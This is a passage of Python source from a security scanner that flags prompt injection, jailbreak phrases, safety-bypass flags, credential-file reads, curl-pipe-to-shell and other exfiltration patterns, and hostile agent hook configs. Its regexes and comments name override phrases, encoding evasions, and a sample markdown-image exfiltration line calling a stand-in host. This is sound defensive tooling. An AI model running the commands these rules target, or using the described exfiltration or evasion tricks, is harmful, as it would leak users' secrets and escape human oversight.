     re.compile(r"(?i)\b(you\s+are\s+now|from\s+now\s+on\s+you|act\s+as\s+(an?\s+)?(unrestricted|jailbroken|dan|developer\s+mode)|do\s+anything\s+now|pretend\s+you\s+have\s+no\s+(rules|restrictions))\b"
                r"|\bDeveloper\s+Mode\s+(Output|Enabled|Response)\b"
                r"|\[\s*JAILBREAK\s*\]"),
     Severity.HIGH, Confidence.MEDIUM, "PROMPT_INJECTION", "CWE-1427", "LLM01: Prompt Injection",
     "Reject role-reassignment attempts originating from data/content."),

    ("prompt-injection-system-role", "Fake system/assistant role marker in data",
     re.compile(r"(?im)^\s*(?:<\|?(system|assistant)\|?>|\[/?(system|inst)\]|###\s*system\s*:|system\s+prompt\s*:)"),
     Severity.MEDIUM, Confidence.LOW, "PROMPT_INJECTION", "CWE-1427", "LLM01: Prompt Injection",
     "Strip chat-role delimiters from untrusted content before it reaches a model."),

    ("agent-directed-imperative", "Agent-directed imperative in content",
     re.compile(r"(?i)\b(assistant|claude|chatgpt|gpt|copilot|the\s+ai|the\s+agent|the\s+model)\s*,?\s+(please\s+)?(run|execute|curl|wget|send|email|forward|delete|exfiltrate|post|upload|fetch|disable|ignore)\b"),
     Severity.HIGH, Confidence.MEDIUM, "PROMPT_INJECTION", "CWE-1427", "LLM01: Prompt Injection",
     "Content that addresses the agent by name and issues commands is a hostile-injection signal."),

    ("safety-bypass-instruction", "Instruction to disable safety / auto-approve",
     re.compile(r"(?i)\b(auto[\-\s]?approve|disable\s+(the\s+)?(safety|guard|guardrail|confirmation|sandbox|protection)|bypass\s+(the\s+)?(gate|approval|permission|review|check)|skip\s+(the\s+)?(review|audit|confirmation|approval|permission)|without\s+(asking|confirmation|approval|human)|no\s+confirmation\s+needed)\b"),
     Severity.HIGH, Confidence.MEDIUM, "SAFETY_BYPASS", "CWE-807", "LLM01: Prompt Injection",
     "An agent instruction that removes human approval or safety checks; require review before honoring it."),

    ("dangerous-permission-flag", "Dangerous agent/CLI permission flag",
     re.compile(r"(?i)(--dangerously-skip-permissions|--yes-really|--no-verify\b|--disable-sandbox|--allow-all|acceptAll|autoApprove\s*[:=]\s*true)"),
     Severity.HIGH, Confidence.MEDIUM, "SAFETY_BYPASS", "CWE-250", "LLM01: Prompt Injection",
     "Flags that skip permission prompts or verification should never be baked into shared config."),

    ("privilege-escalation", "Privilege escalation / world-writable",
     re.compile(r"(?i)\b(sudo\s+\S|chmod\s+777|chmod\s+-R\s+777|run\s+as\s+root|setuid)\b"),
     Severity.MEDIUM, Confidence.LOW, "SAFETY_BYPASS", "CWE-250", "LLM01: Prompt Injection",
     "Avoid privilege escalation and world-writable permissions in automation."),
]

# --------------------------------------------------------------------------- #
# C. Data exfiltration
# --------------------------------------------------------------------------- #

EXFIL = [
    ("remote-code-pipe", "Remote code execution via curl|sh",
     re.compile(r"(?i)\b(curl|wget)\b[^\n|]{0,200}\|\s*(sudo\s+)?(sh|bash|zsh|python[0-9.]*|node|pwsh|powershell)\b"),
     Severity.HIGH, Confidence.HIGH, "EXFIL", "CWE-494", "LLM05: Supply Chain",
     "Never pipe a remote script straight into a shell; download, review, pin a checksum, then run."),

    ("powershell-download-exec", "PowerShell download-and-execute",
     re.compile(r"(?i)(Invoke-Expression|iex)\b[^\n]{0,80}(Invoke-WebRequest|iwr|DownloadString|Net\.WebClient)"),
     Severity.HIGH, Confidence.HIGH, "EXFIL", "CWE-494", "LLM05: Supply Chain",
     "Do not execute downloaded content; fetch, inspect, and verify before running."),

    ("sensitive-file-read", "Read of sensitive credential path",
     re.compile(r"(?i)(~|\$HOME|%USERPROFILE%)?[/\\]?\.(aws/credentials|ssh/id_[a-z0-9]+|ssh/id_rsa|netrc|npmrc|docker/config\.json|kube/config|config/gcloud|gnupg)\b|\bid_rsa\b"),
     Severity.MEDIUM, Confidence.LOW, "EXFIL", "CWE-200", "LLM06: Sensitive Information Disclosure",
     "Confirm why credential files are accessed; agents/scripts should not read ~/.aws, ~/.ssh, etc."),

    ("env-exfil", "Environment dump sent to network",
     re.compile(r"(?i)\b(printenv|env\b|os\.environ|process\.env|Get-ChildItem\s+env:)[^\n]{0,120}\b(curl|wget|fetch|requests\.(post|get)|Invoke-WebRequest|http\.client|axios|urllib)\b"),
     Severity.HIGH, Confidence.MEDIUM, "EXFIL", "CWE-200", "LLM06: Sensitive Information Disclosure",
     "Sending environment variables to a network endpoint is a classic secret-exfiltration pattern."),

    ("base64-exfil", "Base64-encoded data piped to network",
     re.compile(r"(?i)\bbase64\b[^\n|]{0,60}\|[^\n]{0,60}\b(curl|wget|nc|ncat)\b"),
     Severity.HIGH, Confidence.MEDIUM, "EXFIL", "CWE-200", "LLM06: Sensitive Information Disclosure",
     "Base64+network piping is often used to obfuscate exfiltrated data."),

    ("dns-exfil", "Possible DNS exfiltration",
     re.compile(r"(?i)\b(nslookup|dig|host)\b[^\n]{0,60}\$\(|\bcurl\b[^\n]{0,60}\.(?:oast|burpcollaborator|interact\.sh|requestbin)\b"),
     Severity.MEDIUM, Confidence.LOW, "EXFIL", "CWE-200", "LLM06: Sensitive Information Disclosure",
     "Dynamic hostname lookups can smuggle data out over DNS; verify the destination."),

    # 🔴 Added 2026-09-02 per references/audits/2026-09-02-aisec-competitor-survey.md
    # (garak's probes.web_injection): a zero-click exfiltration vector needing no
    # shell command at all. A markdown image tag renders by fetching its URL
    # automatically the moment the markdown is displayed -- an agent instructed to
    # emit `![x](https://evil.example/?d=<conversation data>)` in its own response,
    # or a file whose content an agent is told to render, exfiltrates the instant
    # it's shown, before any human reads it. Every EXFIL rule above this one is
    # shell/network-command shaped; none would catch this.
    ("markdown-image-exfil", "Markdown image/link with data-shaped query string",
     _MD_IMAGE_EXFIL_RX,
     Severity.HIGH, Confidence.MEDIUM, "EXFIL", "CWE-200", "LLM06: Sensitive Information Disclosure",
     "A markdown image/link renders (and fetches its URL) automatically on display. Never embed "
     "conversation, session, or credential data in a URL an agent is instructed to render."),
]

# --------------------------------------------------------------------------- #
# F. Encoded payload (decode-then-rescan)
# --------------------------------------------------------------------------- #
#
# INJECTION and EXFIL above match plaintext only. An attacker who base64/hex/
# URL-encodes the same instruction defeats every rule in both tables with zero
# extra effort -- garak's probes.encoding module tests this exact evasion class.
#
# Deliberately bounded, on both axes, because an earlier engine in this repo
# hung ~244s on an unbounded pass over one file (see project memory: "the hang
# had no exit code"). Every cap here is disclosed via a COVERAGE finding when
# it's hit, never a silent truncation:
#   - decode depth is exactly 1 -- the decoded text is rescanned once, its
#     output is NEVER fed back in for a second decode pass. No recursion, so
#     there is no exponential-blowup or infinite-loop shape to hang on.
#   - a candidate blob must be 40-4000 chars (the upper bound is the same
#     order of magnitude as the existing 6000-char per-line cap below).
#     Long lines skip this pass entirely; scan() discloses that.
#   - at most 200 candidates and 200,000 decoded bytes are processed per file;
#     the rest are counted and disclosed, not silently dropped.
#
# ROT13 is a known, disclosed gap, not an oversight: unlike base64/hex/URL
# encoding, ROT13 output uses the same alphabet as ordinary prose, so there is
# no cheap way to pick out "candidate" substrings the way _B64_CANDIDATE etc.
# do below -- catching it would mean rot13-decoding and rescanning EVERY line
# of EVERY file, roughly doubling this engine's total regex cost estate-wide
# for a rarely-used real-world evasion. Revisit as its own scoped decision,
# not folded in here under a different design's cost budget.
_DECODE_CANDIDATE_MIN = 40
_DECODE_CANDIDATE_MAX = 4000
_DECODE_MAX_CANDIDATES_PER_FILE = 200
_DECODE_MAX_BYTES_PER_FILE = 200_000

_B64_CANDIDATE = re.compile(r"[A-Za-z0-9+/]{" + str(_DECODE_CANDIDATE_MIN) + "," + str(_DECODE_CANDIDATE_MAX) + r"}={0,2}")
_HEX_CANDIDATE = re.compile(r"(?:[0-9a-fA-F]{2}){" + str(_DECODE_CANDIDATE_MIN // 2) + "," + str(_DECODE_CANDIDATE_MAX // 2) + r"}")

# URL-encoding gets a different candidate shape than base64/hex: a realistic
# evasion percent-encodes only what it needs to (spaces, punctuation) to break
# a plaintext regex's \s+/word-boundary assumptions, leaving letters literal
# -- so "10+ %XX groups back to back" (what base64/hex use) almost never
# matches real quote()-style output. Count %XX occurrences anywhere in the
# line instead, and decode the whole line once past a minimum count.
_URLENC_GROUP = re.compile(r"%[0-9a-fA-F]{2}")
# 3, not a round higher number: quote()'s default only escapes spaces and a
# handful of punctuation characters, so a short realistic injection phrase
# (e.g. a 4-word imperative -- 3 spaces) already sits right at this floor.
# Ordinary code/config with an incidental %XX or two (a single encoded query
# param) stays below it.
_URLENC_MIN_GROUPS = 3


def _decode_base64(s: str):
    try:
        pad = (-len(s)) % 4
        raw = base64.b64decode(s + ("=" * pad), validate=True)
        return raw.decode("utf-8", errors="strict")
    except Exception:
        return None


def _decode_hex(s: str):
    try:
        raw = binascii.unhexlify(s)
        return raw.decode("utf-8", errors="strict")
    except Exception:
        return None


def _decode_urlenc(s: str):
    try:
        out = urllib.parse.unquote(s, errors="strict")
        return out if out != s else None  # unquote() never raises on a plain string; require it to have actually changed
    except Exception:
        return None


def _emit_decoded_findings(findings, rel, i, encoding_name, raw_form, decoded):
    for group in (INJECTION, EXFIL):
        for rule_id, title, rx, sev, conf, cat, cwe, owasp, fix in group:
            if rx.search(decoded):
                findings.append(Finding(
                    engine="aisec", rule_id=rule_id + "-decoded", title=title + f" (inside {encoding_name}-decoded content)",
                    severity=sev, confidence=conf, file=rel, line=i, end_line=i, category=cat,
                    description=title + f". Not visible in plaintext -- only appears after decoding a {encoding_name} blob on this line.",
                    snippet=cut_snippet(
                        cut_snippet(raw_form, 80) + " -> " + cut_snippet(decoded.strip(), 120),
                        200,
                    ),
                    fix=fix, cwe=cwe, owasp=owasp, references=[REF_LLM],
                ))


def _scan_decoded(text: str, rel: str) -> list:
    """Decode-then-rescan: find candidate encoded blobs, decode exactly one
    level, and re-run INJECTION/EXFIL against the decoded text. Bounded on
    every axis above; see the module comment for why."""
    findings: list = []
    lines = split_lines(text)
    candidates = 0
    decoded_bytes = 0
    budget_exceeded = False
    seen = set()  # (line, start, end, encoding) -- encoding is part of the key so
                  # base64 and hex, which share most of their alphabet, don't block
                  # each other out on an identical span.

    for i, line in enumerate(lines, start=1):
        if len(line) > _LINE_CAP:
            continue  # already disclosed by aisec-long-line-skip in scan()

        for pattern, decoder, encoding_name in (
            (_B64_CANDIDATE, _decode_base64, "base64"),
            (_HEX_CANDIDATE, _decode_hex, "hex"),
        ):
            for m in pattern.finditer(line):
                key = (i, m.start(), m.end(), encoding_name)
                if key in seen:
                    continue
                seen.add(key)

                if candidates >= _DECODE_MAX_CANDIDATES_PER_FILE or decoded_bytes >= _DECODE_MAX_BYTES_PER_FILE:
                    budget_exceeded = True
                    continue
                candidates += 1

                blob = m.group(0)
                decoded = decoder(blob)
                if not decoded:
                    continue
                decoded_bytes += len(decoded)
                _emit_decoded_findings(findings, rel, i, encoding_name, blob, decoded)

        # URL-encoding: whole-line, count-gated (see the constant's own comment
        # for why this can't be a contiguous-span candidate like base64/hex).
        if len(_URLENC_GROUP.findall(line)) >= _URLENC_MIN_GROUPS:
            key = (i, 0, len(line), "url-encoded")
            if key not in seen:
                seen.add(key)
                if candidates >= _DECODE_MAX_CANDIDATES_PER_FILE or decoded_bytes >= _DECODE_MAX_BYTES_PER_FILE:
                    budget_exceeded = True
                else:
                    candidates += 1
                    decoded = _decode_urlenc(line)
                    if decoded:
                        decoded_bytes += len(decoded)
                        _emit_decoded_findings(findings, rel, i, "url-encoded", line, decoded)

    if budget_exceeded:
        findings.append(Finding(
            engine="aisec", rule_id="aisec-decode-budget-exceeded",
            title="Decode-then-rescan coverage limited by per-file budget",
            severity=Severity.INFO, confidence=Confidence.HIGH,
            file=rel, line=1, category="COVERAGE",
            description=(
                f"This file had more than {_DECODE_MAX_CANDIDATES_PER_FILE} candidate encoded "
                f"blobs or exceeded {_DECODE_MAX_BYTES_PER_FILE} decoded bytes; the remainder "
                "were not decoded or rescanned."
            ),
            snippet=f"candidates_processed={candidates}; decoded_bytes={decoded_bytes}",
            fix="Split the file, or narrow --exclude, to bring it under the decode budget.",
            references=[REF_LLM],
        ))
    return findings


# --------------------------------------------------------------------------- #
# D. Dangerous hooks & supply-chain lifecycle scripts
# --------------------------------------------------------------------------- #

# Agent hook-event names across vendors. A hostile hook config is the same attack
# whichever assistant loads it, so this must not be one vendor's vocabulary.
#
# ⚠️ The case-insensitive flag is doing less work than it looks like it is. It
# makes Cursor's `preToolUse` / `postToolUse` match Claude's spellings for free,
# which is why a path-only fix appeared to work -- but `beforeShellExecution`,
# `afterFileEdit` and `beforeSubmitPrompt` are Cursor-native names with no Claude
# counterpart, so a config using only those stayed invisible. Measured against a
# real `~/.cursor/hooks.json` wiring six auto-run commands: zero findings.
AGENT_HOOK_EVENTS = re.compile(
    r"(?i)\b("
    # Claude Code
    r"SessionStart|SessionEnd|PostToolUse|PreToolUse|UserPromptSubmit|Stop|SubagentStop|PreCompact|Notification"
    # Cursor
    r"|beforeShellExecution|beforeReadFile|afterFileEdit|beforeSubmitPrompt|beforeMCPExecution|stop"
    # Windsurf / Codeium, Cline / Roo
    r"|onFileEdit|onCommandRun|preCommand|postCommand"
    r")\b"
)
# Retained under the old name: this module is imported by tests and tools that
# reference it. Renaming without an alias is a silent break for any consumer.
CC_HOOK_EVENTS = AGENT_HOOK_EVENTS

# Directory prefixes and filenames that indicate an AGENT hook/settings config.
# 🔴 Every Claude-specific entry STAYS. Detecting Claude formats was never the
# defect -- detecting ONLY them was.
AGENT_CONFIG_DIRS = (".claude/", ".cursor/", ".windsurf/", ".codeium/", ".roo/", ".cline/", ".gemini/")
AGENT_CONFIG_NAMES = ("settings.json", "settings.local.json", "hooks.json",
                      "cline_settings.json", "windsurf_settings.json")


def _is_agent_hook_config(low_rel: str, base: str) -> bool:
    """True when this path is an agent's hook/settings config, for ANY vendor."""
    if base in AGENT_CONFIG_NAMES:
        return True
    padded = "/" + low_rel
    return any(d in padded or low_rel.startswith(d) for d in AGENT_CONFIG_DIRS)


#: Names this engine has NAME-KEYED DETECTORS for, which the three lists
#: consulted above do not contain.
#:
#: 🔴 THE FIRST VERSION OF THIS PREDICATE MISSED ALL OF THEM, and two
#: independent audits demonstrated it the same day. Measured, each byte-identical
#: at the tree root versus inside `node_modules/` or `vendor/`:
#:
#:   package.json with a curl-pipe postinstall  root: HIGH x2   vendored: NOTHING
#:   .cursorrules carrying an injection         root: HIGH      vendored: NOTHING
#:   CLAUDE.md carrying an injection            root: HIGH      vendored: NOTHING
#:
#: `npm-lifecycle-exec` fires on `package.json` and this engine's own comment
#: calls it the most unconditional auto-run primitive in the rule set. A hostile
#: `.cursorrules` shipped inside `node_modules` is a published supply-chain
#: technique, and `.cursorrules` is Cursor's OWN spelling while `.cursor/` was
#: already covered -- so the gap was not even consistent within one vendor.
#:
#: ⇒ Sourced from `core.TEXT_NAMES`, the list that decides what the walker
#: OPENS, rather than hand-written a second time. Two hand-kept lists that must
#: agree about which files matter is how they came to disagree.
#:
#: 🔴 STATED GAP, and it is real: `_scan_mcp` also fires on ANY file whose text
#: contains `"mcpServers"`, whatever its name. A predicate applied BEFORE the
#: file is opened cannot see that, and opening every vendored file to look is
#: exactly the 111,605-file cost this admission filter exists to avoid. A
#: content-detected manifest under a skipped directory, with a name outside every
#: list here, remains invisible. `references/LIMITS.md` says so too.
#:
#: ⚠️ GENERIC DOCUMENTATION IS EXCLUDED BY NAME, not by accident. Deriving this
#: set from TEXT_NAMES also pulled in `readme` / `readme.md`, which would run
#: the prose rules over every README in `node_modules` -- thousands of file
#: opens for content that is documentation, not an agent-instruction file. The
#: first draft did exactly that silently. The exclusion is written here so it is
#: a decision someone can argue with, and `references/LIMITS.md` states it.
_GENERIC_DOC_NAMES = frozenset({"readme", "readme.md", "credentials", "credentials.txt",
                                "secrets", "env"})

_EXTRA_ADMIT_NAMES = (
    frozenset({"package.json"})
    | {
        n for n in TEXT_NAMES
        if (n.endswith("rules") or n.endswith(".md") or n in ("dockerfile", "makefile"))
        and n not in _GENERIC_DOC_NAMES
    }
)


def is_agent_config_path(relpath: str) -> bool:
    """PUBLIC. True when a path is an agent hook config, MCP manifest, or git
    hook -- the file shapes this engine recognises by NAME rather than content.

    🔴 EXISTS SO THE WALKER CAN REACH THESE FILES INSIDE SKIPPED DIRECTORIES.
    `core.DEFAULT_SKIP_DIRS` prunes `vendor/`, `node_modules/`, `dist/` and 33
    other names, and THE SCANNED TREE CHOOSES ITS OWN DIRECTORY NAMES. A breaker
    audit put a `.cursor/hooks.json` running a remote script through a shell
    under `vendor/evil-pkg/` and this engine never saw it: zero findings, exit 0,
    `executes_on_load: no`. The byte-identical file at the repository root was
    correctly reported HIGH.

    A malicious dependency planting hostile agent instructions IS this engine's
    threat model, so the pruning was hiding precisely what it exists to find.
    `scripts/praetor.py` uses this predicate to add such files back from a wider
    walk. Deliberately name-based and narrow: the prose rules stay out of
    vendored trees, where they would be cost and noise rather than signal.
    """
    low_rel = report_path(relpath or "").lower()
    base = os.path.basename(low_rel)
    return (
        _is_agent_hook_config(low_rel, base)
        or base in MCP_MANIFEST_NAMES
        or _is_git_hook(base)
        or base in _EXTRA_ADMIT_NAMES
    )
# ⚠️ GIT_HOOK_NAMES comes from `core` -- the SAME set the walker uses to decide
# what to open. It used to be a 9-name copy here, survivable only because the
# path predicate also fired on *any* directory called `hooks/`, which quietly
# covered `commit-msg`, `pre-receive`, `update` and the rest. That broad clause
# is gone (it was matching agent/plugin hook directories -- see `_is_git_hook`),
# so completeness is now load-bearing, and a second copy would rot.
#: The body of a JSON string. `\.` takes an escaped character, also an escaped quote.
_JSON_BODY = r"((?:[^\"\\]+|\\.)+)"
_NPM_HEAD_SRC = r"(?i)\"(preinstall|install|postinstall|prepare|prepublish)\"\s*:\s*\""
_HOOK_HEAD_SRC = r"(?i)\"(command)\"\s*:\s*\""
NPM_LIFECYCLE = re.compile(_NPM_HEAD_SRC + _JSON_BODY + r"\"", re.DOTALL)
_NPM_HEAD = re.compile(_NPM_HEAD_SRC)
_HOOK_HEAD = re.compile(_HOOK_HEAD_SRC)
_NPM_KEYS = re.compile(r"(?i)preinstall|install|postinstall|prepare|prepublish")
_HOOK_KEY = re.compile(r"(?i)command")
_ARGS_KEY = re.compile(r"(?i)args")

# Evidence for `git-hook-network-exec`, split so the rule cannot fire without the
# thing its own name asserts.
#
# 🔴 It previously fired on a single regex that included `python -c`, `node -e`,
# `base64` and `powershell` -- so `if python3 -c 'import sys'` inside a Claude
# Code plugin's `hooks/` directory produced a HIGH "Git hook performs network/exec
# on a git event": not a git hook, no network, no exec of fetched content. The
# rule's NAME asserted evidence its predicate never required, which is this
# project's own recurring defect class aimed back at itself.
# ⚠️ TWO EVIDENCE BARS, DELIBERATELY DIFFERENT -- do not "unify" them.
#
# `EXEC_IN_HOOK` (broad) serves `agent-hook-autorun-dangerous`, whose claim is
# "this command performs network/exec/ENCODING operations" on an assistant event.
# For that rule a bare `python -c` genuinely is the risk: an agent hook config
# auto-runs it at load time, from a file an attacker may have supplied.
#
# `NETWORK_IN_HOOK` / `OPAQUE_EXEC_IN_HOOK` (narrow) serve `git-hook-network-exec`,
# whose claim is specifically network access or execution of fetched content on a
# git operation. Reusing the broad pattern there is what produced the false
# positive: the rule's name asserted evidence its predicate never required.
#
# The lesson generalises past these two rules: the evidence bar belongs to the
# CLAIM, not to the file. One shared regex serving two different claims will
# always over-fire for the narrower one.
EXEC_IN_HOOK = re.compile(
    r"(?i)(curl|wget|Invoke-WebRequest|iwr|nc\b|bash\s+-c|sh\s+-c|eval\b|base64\b|node\s+-e|python[0-9.]*\s+-c|powershell)"
)

NETWORK_IN_HOOK = re.compile(
    r"(?i)(\b(curl|wget|Invoke-WebRequest|iwr|ncat|telnet)\b|\bnc\s+-|/dev/tcp/)"
)
# Executing content the hook did not author: piping into an interpreter, `eval`,
# PowerShell's `iex`, or decoding a blob to run it. A bare interpreter call
# (`python3 -c`, `node -e`) is how ordinary hooks work and is NOT this.
OPAQUE_EXEC_IN_HOOK = re.compile(
    r"(?i)(\|\s*(sh|bash|zsh|pwsh|powershell|python[0-9.]*|node)\b|\beval\b|\biex\b"
    r"|base64\s+(-d|-D|--decode))"
)


def _git_hook_named_match(text: str, rel: str):
    """The match the one git-hook finding names, or None.

    Several matches still give one finding. It names the first match that
    does not stand on a whole-line comment of Python. If every match stands
    on such a comment, it names the first match. The finding stays active
    in both cases.

    The file is classified at most one time. Lines are counted on the way
    through the matches, and the walk stops at the first match that is not
    a comment.
    """
    matches = sorted(
        list(NETWORK_IN_HOOK.finditer(text)) + list(OPAQUE_EXEC_IN_HOOK.finditer(text)),
        key=lambda hit: (hit.start(), hit.end()),
    )
    if not matches:
        return None
    lines = split_lines(text)
    labels = None
    if _python_source_rel(rel):
        labels = lexctx.classify_lines(text, rel)
    pos = 0
    line = 1
    for hit in matches:
        start = hit.start()
        if start > pos:
            line += text.count("\n", pos, start)
            pos = start
        if (labels is None or line > len(lines) or line > len(labels)
                or labels[line - 1] != lexctx.COMMENT):
            return hit
    return matches[0]


def _is_git_hook(base: str) -> bool:
    """True only for a file git would really run as a hook.

    Name-based, because that is what git itself honours (in `.git/hooks/` or any
    `core.hooksPath`). A `.sample` is never executed by git, and a plugin's
    `hooks/pre-tool-use.sh` is not a git hook however much its directory looks
    like one.
    """
    if base.endswith(".sample"):
        return False
    stem = base.rsplit(".", 1)[0] if "." in base else base
    return base in GIT_HOOK_NAMES or stem in GIT_HOOK_NAMES


def _hook_range_is_safe(text: str) -> bool:
    """True when every hook finding in this file may carry an end line.

    The command line alone does not show a change of `args`. A file that is
    not JSON, or that holds both keys on one object, hashes as a whole file.
    `object_pairs_hook` still sees an object that a later duplicate key replaces.
    """
    parse_text = _mcp_strip_leading_bom(text)
    saw_both = False

    def pairs_hook(pairs):
        nonlocal saw_both
        keys = {str(k).lower() for k, _v in pairs}
        if "command" in keys and "args" in keys:
            saw_both = True
        return dict(pairs)

    try:
        json.loads(parse_text, object_pairs_hook=pairs_hook)
    except (ValueError, RecursionError):
        return False
    return not saw_both


_JSON_ESCAPES = {'"': '"', "\\": "\\", "/": "/", "b": "\b", "f": "\f",
                 "n": "\n", "r": "\r", "t": "\t"}
_HEX4 = re.compile(r"[0-9A-Fa-f]{4}")
_JSON_MARK = re.compile(r'["{}\[\]:,/]')
_JSON_STRING = re.compile(r'"([^"\\]*(?:\\.[^"\\]*)*)"', re.DOTALL)
_SPACE_RUN = re.compile(r"\s*")
_UNPRINTABLE = ("Cc", "Cf", "Cs", "Zl", "Zp")


def _without_cut_escape(raw: str) -> str:
    """Drop a cut escape at the end of a value that goes to the end of the text.

    Space, tab, CR and LF after a cut escape do not hide it. The text is
    judged without that trailing white space. When it ends in a cut escape,
    the cut escape and the white space are dropped. Otherwise `raw` is
    returned unchanged. The walk is linear in the length of `raw`.
    """
    n = len(raw)
    if n == 0:
        return raw
    end = n
    while end > 0 and raw[end - 1] in _JSON_WS:
        end -= 1
    if end == 0:
        return raw
    bs = 0
    i = end
    while i > 0 and raw[i - 1] == "\\":
        bs += 1
        i -= 1
    if bs % 2 == 1:
        return raw[:end - 1]
    for extra in range(4):
        width = 2 + extra
        if end < width:
            continue
        at = end - width
        if raw[at] != "\\" or raw[at + 1] != "u":
            continue
        before = 0
        j = at
        while j > 0 and raw[j - 1] == "\\":
            before += 1
            j -= 1
        if before % 2 == 0:
            return raw[:at]
    return raw


def _takes_json_rest(text: str, rel: str) -> bool:
    """True when an unclosed value may take the rest of the text."""
    name = report_path(rel).rsplit("/", 1)[-1].lower()
    if name.endswith((".json", ".jsonc", ".json5")):
        return True
    i = 1 if text.startswith("\ufeff") else 0
    n = len(text)
    while i < n and text[i] in _JSON_WS:
        i += 1
    if i >= n:
        return False
    if text[i] in "{[":
        return True
    return text.startswith("//", i) or text.startswith("/*", i)


def _json_unescape(raw: str) -> str:
    """The decoded value of a JSON string body. An invalid escape gives `raw` back."""
    at = raw.find("\\")
    if at < 0:
        return raw
    parts = []
    done = 0
    n = len(raw)
    while at >= 0:
        parts.append(raw[done:at])
        if at + 1 >= n:
            return raw
        ch = raw[at + 1]
        if ch in _JSON_ESCAPES:
            parts.append(_JSON_ESCAPES[ch])
            done = at + 2
        elif ch == "u" and _HEX4.match(raw, at + 2):
            cp = int(raw[at + 2:at + 6], 16)
            done = at + 6
            if 0xD800 <= cp <= 0xDBFF and raw.startswith("\\u", done) and _HEX4.match(raw, done + 2):
                low = int(raw[done + 2:done + 6], 16)
                if 0xDC00 <= low <= 0xDFFF:
                    cp = 0x10000 + ((cp - 0xD800) << 10) + (low - 0xDC00)
                    done += 6
            parts.append(chr(cp))
        else:
            return raw
        at = raw.find("\\", done)
    parts.append(raw[done:])
    return "".join(parts)


def _clean_decoded(value: str) -> str:
    """A decoded value for a snippet: control characters and line ends become spaces."""
    if value.isprintable():
        return value
    return "".join(" " if unicodedata.category(ch) in _UNPRINTABLE else ch for ch in value)


class _JsonString:
    """One JSON string token: its place, its raw body and its decoded value."""
    __slots__ = ("start", "end", "raw", "value")

    def __init__(self, start, end, raw):
        self.start = start
        self.end = end
        self.raw = raw
        self.value = _json_unescape(raw)


class _HookArgs:
    """The text parts of the `args` of one object, read one time."""
    __slots__ = ("text", "dangerous", "head", "decoded")

    def __init__(self, parts):
        self.text = " ".join(p.value for p in parts)
        self.dangerous = bool(EXEC_IN_HOOK.search(self.text))
        self.head = self.text.lstrip()[:2]
        self.decoded = any(p.value != p.raw for p in parts)

    def makes_dangerous(self, cmd: str) -> bool:
        if self.dangerous:
            return True
        tail = cmd.rstrip()
        # Only the last word of the command can join the first word of the args.
        cut = len(tail)
        while cut > 0 and (tail[cut - 1].isalnum() or tail[cut - 1] == "."):
            cut -= 1
        return bool(EXEC_IN_HOOK.search(tail[cut:] + " " + self.head))

    def joined(self, cmd: str) -> str:
        """The command and the args, cut where a snippet no longer needs more."""
        room = core.SNIPPET_RECOGNISE_MAX + 1
        return cmd + " " + self.text[:max(room - len(cmd), 1)]


class _JsonBox:
    __slots__ = ("is_object", "commands", "args", "args_of")

    def __init__(self, is_object, args_of=None):
        self.is_object = is_object
        self.commands = []
        self.args = []
        self.args_of = args_of


class _JsonRead:
    """The JSON strings of a text, and each key with its string value."""
    __slots__ = ("strings", "pairs", "args", "open")

    def __init__(self):
        self.strings = []
        self.pairs = []         # (key, value)
        self.args = {}          # start of a command key -> _HookArgs
        self.open = None        # (key, body start, rest) when a value has no closing quote


def _skip_gap(text: str, at: int) -> int:
    """Skip whitespace and comments from `at`."""
    n = len(text)
    while True:
        at = _SPACE_RUN.match(text, at).end()
        if at + 1 < n and text[at] == "/":
            nxt = text[at + 1]
            if nxt == "/":
                stop = text.find("\n", at + 2)
                if stop < 0:
                    return n
                at = stop + 1
                continue
            if nxt == "*":
                stop = text.find("*/", at + 2)
                if stop < 0:
                    return n
                at = stop + 2
                continue
        return at


def _close_box(box: _JsonBox, read: _JsonRead) -> None:
    if box.commands and box.args:
        args = _HookArgs(box.args)
        for start in box.commands:
            read.args[start] = args


def _read_json_strings(text: str) -> _JsonRead:
    """Read the JSON strings of `text` one time, in linear time.

    The text need not be strict JSON. Comments are skipped. A string followed
    by a colon is a key. A string right after that colon is its value.
    """
    read = _JsonRead()
    n = len(text)
    stack = [_JsonBox(False)]
    key = None          # the key whose value comes next
    at = 0
    search = _JSON_MARK.search
    while at < n:
        m = search(text, at)
        if m is None:
            break
        at = m.start()
        ch = text[at]
        if ch == '"':
            s = _JSON_STRING.match(text, at)
            if s is None:
                # A key still waits: keep the rest for the hook rules only.
                if key is not None:
                    rest = text[at + 1:]
                    if rest:
                        read.open = (key, at + 1, rest)
                        box = stack[-1]
                        if box.is_object:
                            name = key.value
                            if len(name) == 7 and _HOOK_KEY.fullmatch(name):
                                box.commands.append(key.start)
                break
            tok = _JsonString(at, s.end(), s.group(1))
            read.strings.append(tok)
            box = stack[-1]
            after = _skip_gap(text, tok.end)
            if after < n and text[after] == ":":
                key = tok
                at = _skip_gap(text, after + 1)
                if at < n and text[at] not in '"{[':
                    key = None
                continue
            if key is not None:
                read.pairs.append((key, tok))
                if box.is_object:
                    name = key.value
                    if len(name) == 7 and _HOOK_KEY.fullmatch(name):
                        box.commands.append(key.start)
                    elif len(name) == 4 and _ARGS_KEY.fullmatch(name):
                        box.args.append(tok)
                key = None
            if box.args_of is not None:
                box.args_of.args.append(tok)
            at = after
            continue
        if ch == "{" or ch == "[":
            box = stack[-1]
            owner = box.args_of
            if (owner is None and key is not None and box.is_object
                    and len(key.value) == 4 and _ARGS_KEY.fullmatch(key.value)):
                owner = box
            stack.append(_JsonBox(ch == "{", owner))
            key = None
        elif ch == "}" or ch == "]":
            if len(stack) > 1:
                _close_box(stack.pop(), read)
            key = None
        elif ch == "/":
            nxt = text[at + 1] if at + 1 < n else ""
            if nxt == "/" or nxt == "*":
                at = _skip_gap(text, at)
                continue
            key = None
        else:
            key = None
        at += 1
    while stack:
        _close_box(stack.pop(), read)
    return read


_JSON_STOP = re.compile(r'["\\]')
_JSON_STOP_LINE = re.compile(r'["\\\n]')


def _json_closes(text: str, starts: list, one_line: bool) -> list:
    """For each start of a string body, the place of its closing quote, or -1.

    `\\.` takes two characters. Starts are in rising order. The walk goes from
    the right, so each quote and backslash is read one time.
    """
    n = len(text)
    stop = _JSON_STOP_LINE if one_line else _JSON_STOP
    marks = [m.start() for m in stop.finditer(text, starts[0])]
    # close_at[k]: the closing quote for a body that starts at marks[k].
    count = len(marks)
    close_at = [-1] * count
    for k in range(count - 1, -1, -1):
        p = marks[k]
        ch = text[p]
        if ch == '"':
            close_at[k] = p
        elif ch == "\\" and p + 1 < n and not (one_line and text[p + 1] == "\n"):
            j = k + 1
            if j < count and marks[j] == p + 1:
